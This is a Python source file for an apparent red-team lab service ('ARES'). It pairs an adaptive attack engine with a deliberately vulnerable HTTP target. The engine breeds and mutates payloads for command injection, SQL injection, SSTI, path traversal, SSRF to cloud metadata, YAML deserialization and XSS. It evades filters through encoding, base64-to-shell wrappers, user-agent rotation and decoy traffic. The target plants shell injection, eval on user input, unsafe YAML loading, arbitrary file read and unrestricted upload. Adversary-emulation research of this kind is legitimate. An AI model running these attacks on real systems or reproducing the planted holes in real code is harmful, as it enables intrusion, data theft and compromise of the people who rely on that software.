#!/usr/bin/env python3
"""ARES Red Team Service v4.0 — Adaptive Attack Engine + Vulnerable Target
===========================================================================
Runs inside the Red container.

Roles:
  1. ATTACK ENGINE — genetic-algorithm-driven payload mutation, adaptive timing,
     stealth evasion, multi-category OWASP coverage. Breeds winning payloads,
     drops losers, evolves across generations.
  2. REALISTIC SERVICE — 7 buried vulnerabilities for Purple to discover and exploit.
     Purple has to scan and find them; nothing is advertised on /.

Vulnerabilities (buried, not advertised):
  /diag?cmd=         — command injection (existing, weak filter)
  /config?data=      — YAML deserialization via unsafe_load
  /debug/eval        — Python eval() on POST body
  /api/proxy?url=    — SSRF, fetches arbitrary URLs
  /backup?file=      — path traversal, reads arbitrary files
  /template?name=    — Jinja2 SSTI
  /upload            — unrestricted file upload (POST multipart)

For DARPA: demonstrates realistic adversary emulation with adaptive,
evolving attack capabilities against a defended target.
"""

import asyncio
import base64
import copy
import hashlib
import json
import logging
import os
import random
import string
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from http.server import HTTPServer, BaseHTTPRequestHandler
from pathlib import Path

logging.basicConfig(level=logging.INFO, format='[RED] %(asctime)s %(message)s')
log = logging.getLogger('red')

PURPLE_HOST = os.environ.get('PURPLE_HOST', 'purple')
PURPLE_PORT = int(os.environ.get('PURPLE_PORT', '9100'))
ADMIN_PORT  = int(os.environ.get('ADMIN_PORT', '9200'))

# ═══════════════════════════════════════════════════════════════
#  GLOBAL STATE
# ═══════════════════════════════════════════════════════════════

STATE = {
    'attacks_sent': 0,
    'attacks_blocked': 0,
    'attacks_succeeded': 0,
    'status': 'ARMED',
    'locked': False,
    'lock_method': '',
    'generation': 0,
    'current_speed': 1.0,
    'top_families': [],
    'mutation_stats': {},
    'round': 0,
}


# ═══════════════════════════════════════════════════════════════
#  USER-AGENT ROTATION
# ═══════════════════════════════════════════════════════════════

USER_AGENTS = [
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36',
    'Mozilla/5.0 (Macintosh; Intel Mac OS X 14_4) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15',
    'Mozilla/5.0 (X11; Linux x86_64; rv:125.0) Gecko/20100101 Firefox/125.0',
    'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Edge/124.0.0.0',
    'curl/8.7.1',
    'python-requests/2.31.0',
    'Wget/1.21.4',
    'ARES-RedTeam/4.0',
    'Go-http-client/2.0',
    'Java/21.0.2',
    'PostmanRuntime/7.37.0',
    'HTTPie/3.2.2',
]

BENIGN_PATHS = [
    '/',
    '/health',
    '/api/health',
    '/api/status',
    '/favicon.ico',
    '/robots.txt',
]


# ═══════════════════════════════════════════════════════════════
#  MUTATION ENGINE — 8 techniques + genetic breeding
# ═══════════════════════════════════════════════════════════════

class MutationEngine:
    """Applies 8 mutation techniques to payloads. Tracks which mutations
    beat the defender and breeds successful variants."""

    TECHNIQUES = [
        'url_encode',
        'separator_swap',
        'ifs_injection',
        'case_randomize',
        'comment_insert',
        'null_byte',
        'wrapper_inject',
        'fragment_crossover',
    ]

    def __init__(self):
        # Track success rate per technique: {technique: [successes, attempts]}
        self.stats = {t: [0, 0] for t in self.TECHNIQUES}

    def mutate(self, payload: str, technique: str = None, donor: str = None) -> tuple:
        """Apply a mutation technique to a payload. Returns (mutated, technique_used)."""
        if technique is None:
            technique = random.choice(self.TECHNIQUES)

        self.stats[technique][1] += 1

        if technique == 'url_encode':
            return self._url_encode(payload), technique
        elif technique == 'separator_swap':
            return self._separator_swap(payload), technique
        elif technique == 'ifs_injection':
            return self._ifs_injection(payload), technique
        elif technique == 'case_randomize':
            return self._case_randomize(payload), technique
        elif technique == 'comment_insert':
            return self._comment_insert(payload), technique
        elif technique == 'null_byte':
            return self._null_byte(payload), technique
        elif technique == 'wrapper_inject':
            return self._wrapper_inject(payload), technique
        elif technique == 'fragment_crossover':
            return self._fragment_crossover(payload, donor), technique
        return payload, technique

    def record_success(self, technique: str):
        if technique in self.stats:
            self.stats[technique][0] += 1

    def get_stats(self) -> dict:
        result = {}
        for t, (s, a) in self.stats.items():
            result[t] = {'successes': s, 'attempts': a, 'rate': round(s / a, 3) if a > 0 else 0.0}
        return result

    def best_techniques(self, n: int = 3) -> list:
        """Return the top-n techniques by success rate."""
        rated = []
        for t, (s, a) in self.stats.items():
            rate = s / a if a > 0 else 0.0
            rated.append((t, rate))
        rated.sort(key=lambda x: x[1], reverse=True)
        return [t for t, _ in rated[:n]]

    # ── Technique implementations ──

    def _url_encode(self, payload: str) -> str:
        """Single, double, or hex URL encoding."""
        mode = random.choice(['single', 'double', 'hex'])
        if mode == 'single':
            return urllib.parse.quote(payload, safe='')
        elif mode == 'double':
            return urllib.parse.quote(urllib.parse.quote(payload, safe=''), safe='')
        else:
            return ''.join(f'%{ord(c):02x}' for c in payload)

    def _separator_swap(self, payload: str) -> str:
        """Swap command separators: ; -> \\n -> $() -> backticks."""
        separators = ['\n', '$()', '`', '|', '%0a', '\r\n', '${IFS}&&']
        old_seps = [';', '&&', '||', '\n', '|']
        new_sep = random.choice(separators)
        result = payload
        for old in old_seps:
            if old in result:
                result = result.replace(old, new_sep, 1)
                break
        return result

    def _ifs_injection(self, payload: str) -> str:
        """Replace spaces with ${IFS} or $IFS or {,} or %09 (tab)."""
        replacements = ['${IFS}', '$IFS', '%09', '{,}', '%20', '+']
        repl = random.choice(replacements)
        return payload.replace(' ', repl)

    def _case_randomize(self, payload: str) -> str:
        """Randomize case of alphabetic characters."""
        return ''.join(
            c.upper() if random.random() > 0.5 else c.lower()
            if c.isalpha() else c
            for c in payload
        )

    def _comment_insert(self, payload: str) -> str:
        """Insert comments at random positions: /**/, #, --."""
        comments = ['/**/', '""', "''", '${Z}', '#\n']
        comment = random.choice(comments)
        if len(payload) < 3:
            return payload + comment
        pos = random.randint(1, len(payload) - 1)
        return payload[:pos] + comment + payload[pos:]

    def _null_byte(self, payload: str) -> str:
        """Inject null bytes at strategic positions."""
        null_variants = ['%00', '\x00', '%2500']
        null = random.choice(null_variants)
        mode = random.choice(['prefix', 'suffix', 'mid'])
        if mode == 'prefix':
            return null + payload
        elif mode == 'suffix':
            return payload + null
        else:
            pos = random.randint(0, max(0, len(payload) - 1))
            return payload[:pos] + null + payload[pos:]

    def _wrapper_inject(self, payload: str) -> str:
        """Wrap in eval/base64/decode constructs."""
        b64 = base64.b64encode(payload.encode()).decode()
        wrappers = [
            f'echo {b64}|base64 -d|sh',
            f'eval $(echo {b64}|base64 -d)',
            f'bash -c "$(echo {b64}|base64 -d)"',
            f'printf "%s" "{payload}" | sh',
            f'sh -c "{payload}"',
            f'bash<<<"{payload}"',
        ]
        return random.choice(wrappers)

    def _fragment_crossover(self, payload: str, donor: str = None) -> str:
        """Combine fragments of two different payloads."""
        if not donor or donor == payload:
            # Self-crossover: shuffle words
            parts = payload.split()
            if len(parts) > 1:
                random.shuffle(parts)
                return ' '.join(parts)
            return payload

        # Take prefix from payload and suffix from donor
        p_split = max(1, len(payload) // 2)
        d_split = max(1, len(donor) // 2)
        return payload[:p_split] + donor[d_split:]


# ═══════════════════════════════════════════════════════════════
#  PAYLOAD GENOME — tracks lineage and fitness
# ═══════════════════════════════════════════════════════════════

class PayloadGenome:
    """A single payload with fitness tracking and lineage."""

    _id_counter = 0

    def __init__(self, method: str, path: str, payload: str, category: str, family: str = None):
        PayloadGenome._id_counter += 1
        self.id = PayloadGenome._id_counter
        self.method = method        # GET or POST
        self.path = path            # target path on Purple
        self.payload = payload      # the attack string
        self.category = category    # OWASP category
        self.family = family or f'{category}_{self.id}'
        self.successes = 0
        self.failures = 0
        self.blocked = 0
        self.generation = 0
        self.mutations_applied = []
        self.last_mutation = None

    @property
    def fitness(self) -> float:
        total = self.successes + self.failures + self.blocked
        if total == 0:
            return 0.5  # untested payloads get neutral score
        # Success is best, failure (non-403) is okay, blocked is worst
        return (self.successes * 3.0 + self.failures * 0.5) / (total * 3.0)

    @property
    def attempts(self) -> int:
        return self.successes + self.failures + self.blocked

    def record(self, status_code: int):
        if status_code == 403:
            self.blocked += 1
        elif 200 <= status_code < 400:
            self.successes += 1
        else:
            self.failures += 1

    def clone(self) -> 'PayloadGenome':
        g = PayloadGenome(self.method, self.path, self.payload, self.category, self.family)
        g.generation = self.generation + 1
        g.mutations_applied = list(self.mutations_applied)
        return g

    def to_dict(self) -> dict:
        return {
            'id': self.id,
            'family': self.family,
            'category': self.category,
            'fitness': round(self.fitness, 3),
            'successes': self.successes,
            'blocked': self.blocked,
            'attempts': self.attempts,
            'generation': self.generation,
            'payload_preview': self.payload[:60],
        }


# ═══════════════════════════════════════════════════════════════
#  SEED PAYLOADS — 16+ diverse payloads across OWASP categories
# ═══════════════════════════════════════════════════════════════

def build_target_url(path: str, params: str = '') -> str:
    base = f'http://{PURPLE_HOST}:{PURPLE_PORT}{path}'
    if params:
        return f'{base}?{params}'
    return base


def create_seed_population() -> list:
    """Generate 16+ diverse seed payloads covering all major OWASP categories."""
    seeds = []

    # CMDi payloads (command injection)
    seeds.append(PayloadGenome('GET', '/api/health', 'target=127.0.0.1%0aid', 'cmdi', 'cmdi_newline'))
    seeds.append(PayloadGenome('GET', '/api/health', 'target=127.0.0.1$(whoami)', 'cmdi', 'cmdi_subshell'))
    seeds.append(PayloadGenome('GET', '/api/health', 'target=127.0.0.1`cat /etc/passwd`', 'cmdi', 'cmdi_backtick'))

    # SQLi payloads
    seeds.append(PayloadGenome('GET', '/api/status', "role=admin' OR '1'='1", 'sqli', 'sqli_or'))
    seeds.append(PayloadGenome('GET', '/api/status', 'role=admin%27%20UNION%20SELECT%20NULL--', 'sqli', 'sqli_union'))
    seeds.append(PayloadGenome('GET', '/api/status', "role=1;WAITFOR DELAY '0:0:5'--", 'sqli', 'sqli_blind'))

    # SSTI payloads (server-side template injection)
    seeds.append(PayloadGenome('GET', '/api/render', 'name={{7*7}}', 'ssti', 'ssti_basic'))
    seeds.append(PayloadGenome('GET', '/api/render', "name={{''.__class__.__mro__[1].__subclasses__()}}", 'ssti', 'ssti_class'))
    seeds.append(PayloadGenome('GET', '/api/render', 'name=${7*7}', 'ssti', 'ssti_dollar'))

    # LFI payloads (local file inclusion / path traversal)
    seeds.append(PayloadGenome('GET', '/api/files', 'path=../../../etc/passwd', 'lfi', 'lfi_basic'))
    seeds.append(PayloadGenome('GET', '/api/files', 'path=....//....//....//etc/passwd', 'lfi', 'lfi_double'))
    seeds.append(PayloadGenome('GET', '/api/files', 'path=/etc/passwd%00.png', 'lfi', 'lfi_nullbyte'))

    # SSRF payloads
    seeds.append(PayloadGenome('GET', '/api/health', 'target=http://169.254.169.254/latest/meta-data/', 'ssrf', 'ssrf_aws'))
    seeds.append(PayloadGenome('GET', '/api/health', 'target=http://127.0.0.1:9200/status', 'ssrf', 'ssrf_internal'))

    # Auth bypass
    seeds.append(PayloadGenome('GET', '/api/status', 'role=admin&debug=true', 'authbypass', 'authbypass_debug'))
    seeds.append(PayloadGenome('GET', '/api/status', 'role=admin&access_token=null', 'authbypass', 'authbypass_null'))

    # Deserialization
    seeds.append(PayloadGenome('GET', '/api/health', 'target=O:8:"stdClass":0:{}', 'deser', 'deser_php'))
    seeds.append(PayloadGenome('GET', '/api/health',
        'target=!!python/object/apply:subprocess.check_output [["id"]]', 'deser', 'deser_yaml'))

    # XSS
    seeds.append(PayloadGenome('GET', '/api/render', 'name=<script>alert(1)</script>', 'xss', 'xss_basic'))
    seeds.append(PayloadGenome('GET', '/api/render', 'name=<img src=x onerror=alert(1)>', 'xss', 'xss_img'))

    return seeds


# ═══════════════════════════════════════════════════════════════
#  GENETIC ALGORITHM — breed, mutate, select
# ═══════════════════════════════════════════════════════════════

class GeneticAttackPool:
    """Manages the population of attack payloads with genetic selection."""

    def __init__(self, mutation_engine: MutationEngine):
        self.engine = mutation_engine
        self.population = create_seed_population()
        self.generation = 0
        self.graveyard = []  # dropped payloads for stats

    def select_payload(self) -> PayloadGenome:
        """Weighted random selection favoring higher fitness."""
        if not self.population:
            self.population = create_seed_population()

        weights = [max(0.01, g.fitness) for g in self.population]
        total = sum(weights)
        r = random.random() * total
        cumulative = 0.0
        for g, w in zip(self.population, weights):
            cumulative += w
            if r <= cumulative:
                return g
        return self.population[-1]

    def breed_cycle(self):
        """Every 5 rounds: drop worst 20%, breed best 20%, apply mutations."""
        self.generation += 1

        # Sort by fitness
        tested = [g for g in self.population if g.attempts > 0]
        untested = [g for g in self.population if g.attempts == 0]

        if len(tested) < 5:
            return  # not enough data yet

        tested.sort(key=lambda g: g.fitness, reverse=True)

        # Drop worst 20%
        cut = max(1, len(tested) // 5)
        survivors = tested[:-cut]
        dropped = tested[-cut:]
        self.graveyard.extend(dropped)

        # Keep top 20% as elite (unchanged)
        elite_count = max(1, len(survivors) // 5)
        elites = survivors[:elite_count]

        # Breed new payloads from the best
        children = []
        best_techniques = self.engine.best_techniques(3)
        for i in range(cut + 2):  # replace dropped + a couple extra
            parent = random.choice(elites)
            child = parent.clone()

            # Apply 1-3 mutations
            num_mutations = random.randint(1, 3)
            donor = random.choice(self.population) if len(self.population) > 1 else None
            for _ in range(num_mutations):
                # Favor techniques that have historically worked
                if best_techniques and random.random() < 0.6:
                    technique = random.choice(best_techniques)
                else:
                    technique = None
                mutated, tech = self.engine.mutate(
                    child.payload,
                    technique=technique,
                    donor=donor.payload if donor else None,
                )
                child.payload = mutated
                child.last_mutation = tech
                child.mutations_applied.append(tech)

            children.append(child)

        self.population = survivors + untested + children
        # Cap population size
        if len(self.population) > 40:
            self.population.sort(key=lambda g: g.fitness, reverse=True)
            self.population = self.population[:40]

        log.info(
            f'Generation {self.generation}: '
            f'{len(self.population)} alive, dropped {len(dropped)}, bred {len(children)}'
        )

    def top_families(self, n: int = 5) -> list:
        """Return top-n payload families by fitness."""
        family_best = {}
        for g in self.population:
            if g.family not in family_best or g.fitness > family_best[g.family].fitness:
                family_best[g.family] = g
        ranked = sorted(family_best.values(), key=lambda g: g.fitness, reverse=True)
        return [g.to_dict() for g in ranked[:n]]

    def population_stats(self) -> dict:
        return {
            'size': len(self.population),
            'generation': self.generation,
            'avg_fitness': round(
                sum(g.fitness for g in self.population) / max(1, len(self.population)), 3
            ),
            'categories': list(set(g.category for g in self.population)),
            'total_bred': PayloadGenome._id_counter,
        }


# ═══════════════════════════════════════════════════════════════
#  ADAPTIVE ATTACK LOOP
# ═══════════════════════════════════════════════════════════════

mutation_engine = MutationEngine()
attack_pool = GeneticAttackPool(mutation_engine)


async def run_attacks():
    """Continuously probe Purple with evolving, mutating payloads."""

    rnd = 0
    recent_blocks = 0  # track blocks in current window
    recent_total = 0
    speed = 1.0  # base delay multiplier

    while True:
        if STATE['locked']:
            log.warning(f'[LOCKED via {STATE["lock_method"]}] All attacks halted.')
            await asyncio.sleep(10)
            continue

        rnd += 1
        STATE['round'] = rnd

        # Randomize payload ordering each round
        round_payloads = list(attack_pool.population)
        random.shuffle(round_payloads)

        # Occasionally send benign requests to blend in (10% chance per round start)
        if random.random() < 0.10:
            benign_path = random.choice(BENIGN_PATHS)
            try:
                url = build_target_url(benign_path)
                req = urllib.request.Request(url, headers={
                    'User-Agent': random.choice(USER_AGENTS),
                })
                urllib.request.urlopen(req, timeout=5)
            except Exception:
                pass

        round_blocks = 0
        round_success = 0

        for genome in round_payloads:
            if STATE['locked']:
                break

            # Build the attack URL
            url = build_target_url(genome.path, genome.payload)
            ua = random.choice(USER_AGENTS)

            try:
                req = urllib.request.Request(url, headers={'User-Agent': ua})
                with urllib.request.urlopen(req, timeout=5) as r:
                    status = r.status
            except urllib.error.HTTPError as e:
                status = e.code
            except Exception:
                status = 0

            # Record results
            genome.record(status)
            STATE['attacks_sent'] += 1

            if status == 403:
                STATE['attacks_blocked'] += 1
                round_blocks += 1
                recent_blocks += 1

                # Payload got blocked: mutate it in-place for next round
                if random.random() < 0.7:
                    donor = random.choice(attack_pool.population) if len(attack_pool.population) > 1 else None
                    mutated, tech = mutation_engine.mutate(
                        genome.payload,
                        donor=donor.payload if donor else None,
                    )
                    genome.payload = mutated
                    genome.last_mutation = tech
                    genome.mutations_applied.append(tech)
            elif 200 <= status < 400:
                STATE['attacks_succeeded'] += 1
                round_success += 1
                # Record which mutation technique led to success
                if genome.last_mutation:
                    mutation_engine.record_success(genome.last_mutation)

            recent_total += 1

            # Random delay jitter: 0.1-2.0s scaled by speed
            jitter = random.uniform(0.1, 2.0) * speed
            await asyncio.sleep(jitter)

        # Adaptive timing: adjust speed based on block rate
        if recent_total > 0:
            block_rate = recent_blocks / recent_total
            if block_rate > 0.7:
                # Getting hammered, slow down
                speed = min(3.0, speed * 1.3)
            elif block_rate < 0.3:
                # Getting through, speed up
                speed = max(0.3, speed * 0.8)
            else:
                # Gradual normalize
                speed = speed * 0.95 + 1.0 * 0.05

        STATE['current_speed'] = round(speed, 2)

        # Breed every 5 rounds
        if rnd % 5 == 0:
            attack_pool.breed_cycle()
            STATE['generation'] = attack_pool.generation
            STATE['top_families'] = attack_pool.top_families(5)
            STATE['mutation_stats'] = mutation_engine.get_stats()

            log.info(
                f'Round {rnd} | Gen {attack_pool.generation} | '
                f'Sent {STATE["attacks_sent"]} | '
                f'Blocked {STATE["attacks_blocked"]} | '
                f'Success {STATE["attacks_succeeded"]} | '
                f'Speed {speed:.2f}x | '
                f'Pop {len(attack_pool.population)}'
            )

            # Reset window counters
            recent_blocks = 0
            recent_total = 0

        # Inter-round pause
        await asyncio.sleep(random.uniform(0.5, 1.5) * speed)


# ═══════════════════════════════════════════════════════════════
#  REALISTIC SERVICE — 7 BURIED VULNERABILITIES
#  Purple must scan and discover these. Nothing is linked from /.
# ═══════════════════════════════════════════════════════════════

class RedServiceHandler(BaseHTTPRequestHandler):

    def do_GET(self):
        """Handle GET requests — public endpoints + buried vulns."""

        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        params = dict(urllib.parse.parse_qsl(parsed.query))

        # ── Public endpoints (legitimate-looking service) ──
        if path == '/':
            self._respond(200, {
                'service': 'Red Team Ops',
                'version': '4.0',
                'status': 'active',
                'endpoints': ['/health', '/status'],
            })
            return

        if path == '/health':
            self._respond(200, {'alive': True, 'locked': STATE['locked']})
            return

        if path == '/status':
            self._respond(200, {
                'attacks_sent': STATE['attacks_sent'],
                'attacks_blocked': STATE['attacks_blocked'],
                'attacks_succeeded': STATE['attacks_succeeded'],
                'generation': STATE['generation'],
                'top_families': STATE['top_families'],
                'mutation_stats': STATE['mutation_stats'],
                'current_speed': STATE['current_speed'],
                'locked': STATE['locked'],
                'lock_method': STATE['lock_method'],
                'round': STATE['round'],
                'population': attack_pool.population_stats(),
            })
            return

        # ── BURIED VULN 1: Command injection via /diag?cmd= ──
        # Left from development. Weak filter — blocks ; and && but nothing else.
        if path == '/diag':
            cmd = params.get('cmd', 'echo ok')
            if ';' in cmd or '&&' in cmd:
                self._respond(403, {'error': 'blocked'})
                return
            try:
                out = subprocess.check_output(
                    cmd, shell=True, stderr=subprocess.STDOUT, timeout=5,
                ).decode('utf-8', errors='replace')
                self._respond(200, {'output': out, 'cmd': cmd})
            except subprocess.TimeoutExpired:
                self._respond(408, {'error': 'timeout'})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── BURIED VULN 2: YAML deserialization via /config?data= ──
        # Developer used yaml.unsafe_load — accepts arbitrary Python objects.
        if path == '/config':
            data = params.get('data', '')
            if data:
                try:
                    import yaml
                    cfg = yaml.unsafe_load(data)
                    self._respond(200, {'loaded': str(cfg)[:500]})
                except Exception as e:
                    self._respond(500, {'error': str(e)[:200]})
            else:
                self._respond(200, {'usage': '/config?data=yaml_string'})
            return

        # ── BURIED VULN 3: Python eval() via /debug/eval ──
        # Hidden debug endpoint — not linked anywhere. GET returns hint.
        if path == '/debug/eval':
            expr = params.get('expr', '')
            if expr:
                try:
                    result = eval(expr)  # deliberately vulnerable
                    self._respond(200, {'result': str(result)[:1000]})
                except Exception as e:
                    self._respond(500, {'error': str(e)[:200]})
            else:
                self._respond(200, {'debug': 'eval endpoint', 'hint': 'POST json or GET ?expr='})
            return

        # ── BURIED VULN 4: SSRF via /api/proxy?url= ──
        # Fetches arbitrary URLs from the server side — no restrictions.
        if path == '/api/proxy':
            target_url = params.get('url', '')
            if not target_url:
                self._respond(400, {'error': 'missing url parameter'})
                return
            try:
                req = urllib.request.Request(target_url, headers={
                    'User-Agent': 'RedTeamProxy/1.0',
                })
                with urllib.request.urlopen(req, timeout=10) as r:
                    body = r.read().decode('utf-8', errors='replace')[:10000]
                    self._respond(200, {
                        'url': target_url,
                        'status': r.status,
                        'body': body,
                        'headers': dict(r.headers),
                    })
            except Exception as e:
                self._respond(502, {'error': str(e)[:200], 'url': target_url})
            return

        # ── BURIED VULN 5: Path traversal via /backup?file= ──
        # Intended for backup downloads — no path sanitization.
        if path == '/backup':
            filepath = params.get('file', '')
            if not filepath:
                self._respond(400, {'error': 'missing file parameter'})
                return
            try:
                # No sanitization — accepts ../../../etc/passwd etc.
                with open(filepath, 'r', errors='replace') as f:
                    content = f.read(65536)
                self._respond(200, {'file': filepath, 'content': content})
            except FileNotFoundError:
                self._respond(404, {'error': f'file not found: {filepath}'})
            except PermissionError:
                self._respond(403, {'error': f'permission denied: {filepath}'})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── BURIED VULN 6: Jinja2 SSTI via /template?name= ──
        # Template rendering with user input directly in the template string.
        if path == '/template':
            name = params.get('name', '')
            if not name:
                self._respond(200, {'usage': '/template?name=value'})
                return
            try:
                from string import Template
                # Use a basic template approach that still exposes SSTI-like behavior
                # Try Jinja2-style rendering if the input contains template markers
                if '{{' in name or '{%' in name:
                    # Simulate Jinja2-like eval for template expressions
                    import re
                    def eval_expr(match):
                        expr = match.group(1).strip()
                        try:
                            return str(eval(expr))  # deliberately vulnerable
                        except Exception as e:
                            return f'[ERROR:{e}]'
                    rendered = re.sub(r'\{\{(.+?)\}\}', eval_expr, name)
                    self._respond(200, {'rendered': rendered, 'template': name})
                else:
                    self._respond(200, {'rendered': f'Hello, {name}!', 'template': name})
            except Exception as e:
                self._respond(500, {'error': str(e)[:200]})
            return

        # ── Catch-all ──
        self._respond(404, {'error': 'not found'})

    def do_POST(self):
        """Handle POST requests — includes /debug/eval and /upload vulns."""

        parsed = urllib.parse.urlparse(self.path)
        path = parsed.path
        content_length = int(self.headers.get('Content-Length', 0))
        content_type = self.headers.get('Content-Type', '')

        # ── BURIED VULN 3 (POST variant): Python eval() via /debug/eval ──
        if path == '/debug/eval':
            body = self.rfile.read(content_length).decode('utf-8', errors='replace')
            try:
                data = json.loads(body)
                expr = data.get('expr', data.get('code', ''))
            except Exception:
                expr = body.strip()
            if expr:
                try:
                    result = eval(expr)  # deliberately vulnerable
                    self._respond(200, {'result': str(result)[:1000]})
                except Exception as e:
                    self._respond(500, {'error': str(e)[:200]})
            else:
                self._respond(400, {'error': 'missing expr or code field'})
            return

        # ── BURIED VULN 7: Unrestricted file upload via /upload ──
        if path == '/upload':
            body = self.rfile.read(content_length)
            upload_dir = Path('/tmp/uploads')
            upload_dir.mkdir(parents=True, exist_ok=True)

            # Extract filename from Content-Disposition or Content-Type
            filename = None

            # Try to parse multipart boundary
            if 'multipart/form-data' in content_type:
                # Simple multipart parsing — extract first file
                try:
                    boundary = content_type.split('boundary=')[1].strip()
                    parts = body.split(f'--{boundary}'.encode())
                    for part in parts:
                        decoded = part.decode('utf-8', errors='replace')
                        if 'filename="' in decoded:
                            fn_start = decoded.index('filename="') + 10
                            fn_end = decoded.index('"', fn_start)
                            filename = decoded[fn_start:fn_end]
                            # File content is after \r\n\r\n
                            header_end = part.find(b'\r\n\r\n')
                            if header_end > 0:
                                file_content = part[header_end + 4:]
                                # Strip trailing boundary markers
                                if file_content.endswith(b'\r\n'):
                                    file_content = file_content[:-2]
                                break
                    else:
                        file_content = body
                except Exception:
                    filename = None
                    file_content = body
            else:
                file_content = body

            if not filename:
                # Generate a filename
                filename = f'upload_{int(time.time())}_{random.randint(1000,9999)}'
                ext = '.bin'
                if content_type == 'application/json':
                    ext = '.json'
                elif content_type.startswith('text/'):
                    ext = '.txt'
                elif 'python' in content_type or 'x-python' in content_type:
                    ext = '.py'
                elif 'shell' in content_type or 'x-sh' in content_type:
                    ext = '.sh'
                filename += ext

            # No extension filtering, no content validation — deliberately vulnerable
            dest = upload_dir / filename
            dest.write_bytes(file_content if isinstance(file_content, bytes) else body)

            self._respond(200, {
                'uploaded': filename,
                'path': str(dest),
                'size': len(file_content if isinstance(file_content, bytes) else body),
                'content_type': content_type,
            })
            return

        # ── Lock endpoint (for Purple to signal lockout) ──
        if path == '/lock':
            body_raw = self.rfile.read(content_length).decode('utf-8', errors='replace')
            try:
                data = json.loads(body_raw)
            except Exception:
                data = {}
            STATE['locked'] = True
            STATE['lock_method'] = data.get('method', 'external')
            STATE['status'] = 'LOCKED'
            log.warning(f'LOCKED by external command: {STATE["lock_method"]}')
            self._respond(200, {'status': 'locked', 'method': STATE['lock_method']})
            return

        self._respond(404, {'error': 'not found'})

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Methods', 'GET, POST, OPTIONS')
        self.send_header('Access-Control-Allow-Headers', 'Content-Type')
        self.end_headers()

    def _respond(self, code: int, data: dict):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header('Content-Type', 'application/json')
        self.send_header('Content-Length', len(body))
        self.send_header('Access-Control-Allow-Origin', '*')
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, fmt, *args):
        pass  # suppress default HTTP logging


def run_service():
    server = HTTPServer(('0.0.0.0', ADMIN_PORT), RedServiceHandler)
    log.info(f'Red service on :{ADMIN_PORT} (7 buried vulns active)')
    server.serve_forever()


# ═══════════════════════════════════════════════════════════════
#  ENTRYPOINT
# ═══════════════════════════════════════════════════════════════

if __name__ == '__main__':
    log.info('=' * 60)
    log.info('  ARES RED TEAM v4.0 — ADAPTIVE ATTACK ENGINE')
    log.info('=' * 60)
    log.info(f'Target:     {PURPLE_HOST}:{PURPLE_PORT}')
    log.info(f'Admin port: {ADMIN_PORT}')
    log.info(f'Seed pool:  {len(attack_pool.population)} payloads')
    log.info(f'Mutations:  {len(MutationEngine.TECHNIQUES)} techniques')
    log.info(f'Vulns:      7 buried endpoints (Purple must discover)')
    log.info('=' * 60)

    # Start HTTP service in background thread
    t = threading.Thread(target=run_service, daemon=True)
    t.start()
    time.sleep(3)

    # Start adaptive attack loop
    asyncio.run(run_attacks())
